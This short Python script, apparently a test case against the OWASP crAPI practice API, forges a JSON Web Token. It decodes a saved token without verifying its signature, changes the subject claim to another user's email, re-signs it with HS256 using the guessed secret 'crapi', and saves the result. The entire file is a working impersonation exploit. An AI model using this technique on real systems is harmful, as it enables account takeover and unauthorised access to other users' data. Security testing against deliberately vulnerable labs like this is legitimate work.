import jwt
from pathlib import Path

# Read the original JWT
original = Path("token.txt").read_text().strip()

# Decode without verifying the signature
payload = jwt.decode(
    original,
    options={"verify_signature": False}
)

# Change the subject to User B
payload["sub"] = "sus@gmail.com"

# Generate a new HS256 token
forged = jwt.encode(
    payload,
    "crapi",
    algorithm="HS256"
)

# Save the generated token
Path("tc02_forged_hs256.txt").write_text(forged)

print(forged)
